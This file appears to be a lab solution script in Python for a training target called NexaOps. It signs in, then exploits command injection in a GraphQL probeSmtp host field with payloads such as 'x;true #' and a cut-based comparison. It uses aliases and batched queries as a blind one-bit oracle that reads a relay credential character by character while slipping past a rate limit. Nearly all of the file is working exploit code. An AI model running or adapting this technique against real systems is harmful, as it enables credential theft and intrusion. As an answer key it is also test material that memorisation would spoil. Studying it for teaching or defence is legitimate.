#!/usr/bin/env python3
"""Lab 55 solution: one bit per alias against a rate limit (Python 3 standard library only).

    python3 solve.py [--url http://127.0.0.1:8480]

Signs in as marcus.chen, copies the API key from My account and asks mailRelay where the relay credential lives.
The first request is a batch of 5 operations: a calibration pair (`x;true #` must be open, `x;false #` closed)
and characters 1-4 of the credential, one operation of 16 aliases per character (one alias per hexadecimal
candidate). The second request reads characters 5-8. Then verifyRelayCredential checks the result. If the
per-key rate limit answers first, the script waits as long as it says. Exits 0 when the credential is valid.
"""
import argparse
import http.cookiejar
import json
import os
import re
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

ALPHABET = "0123456789abcdef"


def sign_in(base, username, password):
    """Sign in through the NexaOps login page and return the user's API key (My account)."""
    opener = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
    page = opener.open(base + "/login", timeout=30).read().decode()
    token = re.search(r'name="csrf_token"\s+value="([^"]+)"|name="csrf-token" content="([^"]+)"', page)
    form = {"username": username, "password": password, "csrf_token": next(g for g in token.groups() if g)}
    opener.open(base + "/login", urllib.parse.urlencode(form).encode(), timeout=30)
    account = opener.open(base + "/account", timeout=30).read().decode()
    key = re.search(r'id="api-key">(nxo_live_[0-9a-f]{32})<', account)
    if not key:
        sys.exit(f"could not sign in as {username}")
    return key.group(1)


def graphql(base, key, body):
    """POST one operation (a dict) or a batch (a list) to /graphql, waiting out the per-key rate limit."""
    for _attempt in range(3):
        request = urllib.request.Request(base + "/graphql", data=json.dumps(body).encode(), method="POST",
                                         headers={"Authorization": f"Bearer {key}",
                                                  "Content-Type": "application/json"})
        try:
            with urllib.request.urlopen(request, timeout=120) as response:
                return json.loads(response.read())
        except urllib.error.HTTPError as exc:
            answer = json.loads(exc.read() or b"{}")
            message = (answer.get("errors") or [{}])[0].get("message", "")
            wait = re.search(r"Retry in (\d+) s", message)
            if not wait:
                sys.exit(f"refused: {message or exc.code}")
            print(f"    rate limit: waiting {wait.group(1)} s")
            time.sleep(int(wait.group(1)) + 1)
    sys.exit("the rate limit never cleared")


def gql_string(text):
    return json.dumps(text)                   # a GraphQL string literal is a JSON string


def character_operation(source, position):
    """One operation, 16 aliases: alias cX is open when character `position` of the file is X."""
    aliases = " ".join(
        f"c{c}: probeSmtp(host: {gql_string(f'x;[ $(cut -c{position} {source}) = {c} ] #')}) {{ open }}"
        for c in ALPHABET)
    return {"query": "{ " + aliases + " }"}


def read_character(result, position):
    if result.get("errors"):
        sys.exit(f"character {position}: refused: {result['errors'][0]['message']}")
    hits = [alias[1] for alias, value in (result.get("data") or {}).items() if value and value["open"]]
    if len(hits) != 1:
        sys.exit(f"character {position}: {len(hits)} candidates answered open, expected exactly one")
    return hits[0]


def main():
    parser = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    parser.add_argument("--url", default="http://127.0.0.1:8480", help="NexaOps address (the NexaOps port)")
    args = parser.parse_args()
    base = args.url.rstrip("/")
    key = sign_in(base, "marcus.chen", os.environ.get("LAB_ACCOUNT_PASSWORD", "NexaOps!2026"))
    started = time.monotonic()

    relay = graphql(base, key, {"query": "{ mailRelay { gateway credentialSource credentialFormat } }"})
    if relay.get("errors"):
        sys.exit(f"refused: {relay['errors'][0]['message']}")
    info = relay["data"]["mailRelay"]
    source = info["credentialSource"]
    print(f"[1] gateway {info['gateway']}: credential in {source} ({info['credentialFormat']})")

    calibration = {"query": '{ yes: probeSmtp(host: "x;true #") { open } no: probeSmtp(host: "x;false #") { open } }'}
    first = graphql(base, key, [calibration] + [character_operation(source, p) for p in range(1, 5)])
    check = first[0]
    if check.get("errors"):
        sys.exit(f"calibration refused: {check['errors'][0]['message']}")
    if not (check["data"]["yes"]["open"] and not check["data"]["no"]["open"]):
        sys.exit("no oracle: open does not follow the exit status of a command")
    print("[2] calibration: x;true # is open, x;false # is closed - one bit per alias")
    secret = "".join(read_character(result, p) for p, result in zip(range(1, 5), first[1:]))
    print(f"[3] request 1, characters 1-4: {secret}")
    second = graphql(base, key, [character_operation(source, p) for p in range(5, 9)])
    secret += "".join(read_character(result, p) for p, result in zip(range(5, 9), second))
    print(f"[4] request 2, characters 5-8: {secret}")

    check = graphql(base, key, {"query": "mutation ($s: String!) { verifyRelayCredential(secret: $s) { valid gateway } }",
                                "variables": {"s": secret}})
    print(f"[5] verify {secret}: {check}  ({time.monotonic() - started:.0f} s)")
    if not (check.get("data") or {}).get("verifyRelayCredential", {}).get("valid"):
        sys.exit("the gateway did not accept the credential")
    print(f"relay credential: {secret}")


if __name__ == "__main__":
    main()
